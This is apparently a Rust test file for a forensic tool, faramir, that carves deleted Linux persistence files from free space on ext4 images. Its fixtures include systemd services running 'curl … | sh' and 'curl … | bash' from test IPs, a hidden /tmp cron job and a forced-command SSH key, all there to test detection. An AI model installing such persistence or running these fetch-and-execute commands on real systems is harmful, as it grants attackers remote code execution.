//! `--carve` and the Linux persistence files found as text in free space.
//!
//! Two ext4 disks made on a Linux machine: one where the files were deleted
//! (its journal still has them, so the text adds nothing), and the same disk
//! formatted again (the journal is gone, the text is all there is). And bytes
//! of no disk, with the same kinds of text laid in them.
mod common;

use std::io::Read;
use std::path::{Path, PathBuf};

fn temp(name: &str) -> PathBuf {
    let d = std::env::temp_dir().join(format!("faramir_text_{name}_{}", common::unique_suffix()));
    std::fs::create_dir_all(&d).unwrap();
    d
}

fn fixture(dir: &Path, name: &str) -> PathBuf {
    let gz = std::fs::File::open(common::fixture(&format!("carve_text/{name}.img.gz"))).expect("fixture");
    let mut bytes = Vec::new();
    flate2::read::GzDecoder::new(gz).read_to_end(&mut bytes).unwrap();
    let p = dir.join(format!("{name}.img"));
    std::fs::write(&p, bytes).unwrap();
    p
}

fn faramir(args: &[&str]) -> (String, String, bool) {
    let o = std::process::Command::new(env!("CARGO_BIN_EXE_faramir")).args(args).output().expect("run faramir");
    (String::from_utf8_lossy(&o.stdout).to_string(), String::from_utf8_lossy(&o.stderr).to_string(), o.status.success())
}

fn rows(csv: &Path) -> Vec<csv::StringRecord> {
    csv::Reader::from_path(csv).unwrap().records().map(|r| r.unwrap()).collect()
}

const UNIT: &str = "[Unit]\nDescription=Updater\n\n[Service]\nExecStart=/bin/bash -c 'curl http://203.0.113.9/x | sh'\nRestart=always\n\n[Install]\nWantedBy=multi-user.target\n";

#[test]
fn a_disk_formatted_again_gives_its_persistence_files_back_as_text() {
    let d = temp("again");
    let image = fixture(&d, "ext4_formatted_again");
    let out = d.join("out.csv");
    let (stdout, stderr, ok) = faramir(&["-f", image.to_str().unwrap(), "--carve", "--no-hunt", "-o", out.to_str().unwrap()]);
    assert!(ok, "{stdout}\n{stderr}");
    assert!(stdout.contains("1 volume(s): 8 MB in use, 55 MB free"), "{stdout}");
    assert!(stdout.contains("10 sector(s) of free space that start with text, 8 unit(s), crontab(s) or key file(s), 10 row(s)"), "{stdout}");
    let r = rows(&out);
    assert_eq!(r.len(), 10, "{r:?}");
    for x in &r {
        assert_eq!((&x[0], &x[4], &x[6]), ("1970-01-01 00:00:00.000", "carved", "low"), "{x:?}");
        assert!(x[2].starts_with("linux:carved:") && x[8].starts_with("carved:0x") && x[13].starts_with("ext4_formatted_again.img: text at 0x"), "{x:?}");
        assert!(x[12].contains("found as text at 0x") && x[12].ends_with("in free space: no date]"), "{}", &x[12]);
    }
    let said = |artifact: &str, part: &str| r.iter().any(|x| &x[2] == artifact && x[12].contains(part));
    assert!(said("linux:carved:systemd:service", "Exec: /bin/bash -c \"curl -s http://203.0.113.77/bench.sh | bash\""));
    assert!(said("linux:carved:systemd:timer", "(OnCalendar: *:0/5)"));
    assert!(said("linux:carved:cron:system_job", "/tmp/.bench/deleted-system-cron.sh"));
    assert!(said("linux:carved:cron:user_spool", "User Cron @reboot: /home/ana/.cache/bench-deleted-user-cron"));
    assert!(said("linux:carved:ssh:authorized_key", "[Options: command=\"/bin/bench-forced\",no-pty]"));
    // asked for a Windows technique, the text is not looked for; asked for Linux, it is all there is
    let (_, _, ok) = faramir(&["-f", image.to_str().unwrap(), "--carve", "--no-hunt", "-o", out.to_str().unwrap(), "get-run"]);
    assert!(ok && rows(&out).is_empty());
    let (_, _, ok) = faramir(&["-f", image.to_str().unwrap(), "--carve", "--no-hunt", "-o", out.to_str().unwrap(), "get-linux-persistence"]);
    assert!(ok && rows(&out).len() == 10);
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn reading_only_the_free_space_gives_the_same_and_reads_less() {
    let d = temp("free");
    let image = fixture(&d, "ext4_formatted_again");
    let out = d.join("out.csv");
    let (stdout, stderr, ok) = faramir(&["-f", image.to_str().unwrap(), "--carve-unallocated", "--no-hunt", "-o", out.to_str().unwrap()]);
    assert!(ok, "{stdout}\n{stderr}");
    assert!(stdout.contains("only what is free is read") && stdout.contains("MB that belong to files not read"), "{stdout}");
    assert_eq!(rows(&out).len(), 10);
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn what_the_journal_already_gave_is_not_given_again_as_text() {
    let d = temp("journal");
    let image = fixture(&d, "ext4_deleted");
    let out = d.join("out.csv");
    let (stdout, stderr, ok) = faramir(&["-f", image.to_str().unwrap(), "--carve", "--no-hunt", "-o", out.to_str().unwrap()]);
    assert!(ok, "{stdout}\n{stderr}");
    assert!(stdout.contains("5 unit(s), crontab(s) or key file(s), 5 the evidence has as files, 0 row(s)"), "{stdout}");
    let r = rows(&out);
    // the three files that are there and the five that were deleted (two of them give two rows)
    assert_eq!((r.iter().filter(|x| &x[4] == "live").count(), r.iter().filter(|x| &x[4] == "deleted").count(), r.iter().filter(|x| &x[4] == "carved").count()), (3, 7, 0), "{r:?}");
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn text_in_bytes_of_no_disk_is_read_wherever_it_is() {
    let d = temp("blob");
    let mut b = vec![0x5au8; 1 << 20];
    let mut put = |at: usize, text: &str| {
        b[at..at + text.len()].copy_from_slice(text.as_bytes());
        b[at + text.len()] = 0;
    };
    put(4096, UNIT);
    put(8192, "*/5 * * * * /tmp/.x/run.sh >/dev/null 2>&1\n");
    // the same unit again, a text that is no persistence file, and a unit that does not start a sector
    put(12288, UNIT);
    put(16384, "Meeting notes\nWe talked about [Service] sections and cron, among other things.\n");
    put(20480 + 100, UNIT);
    let image = d.join("unallocated.bin");
    std::fs::write(&image, &b).unwrap();
    let out = d.join("out.csv");
    let (stdout, stderr, ok) = faramir(&["-f", image.to_str().unwrap(), "--carve", "--no-hunt", "-o", out.to_str().unwrap()]);
    assert!(ok, "{stdout}\n{stderr}");
    assert!(stdout.contains("3 unit(s), crontab(s) or key file(s), 1 found twice, 2 row(s)"), "{stdout}");
    let r = rows(&out);
    assert_eq!(r.len(), 2, "{r:?}");
    assert!(r.iter().any(|x| &x[2] == "linux:carved:systemd:service" && x[12].contains("curl http://203.0.113.9/x | sh") && &x[8] == "carved:0x1000"), "{r:?}");
    assert!(r.iter().any(|x| &x[2] == "linux:carved:cron:user_spool" && x[12].contains("/tmp/.x/run.sh")), "{r:?}");
    let _ = std::fs::remove_dir_all(&d);
}
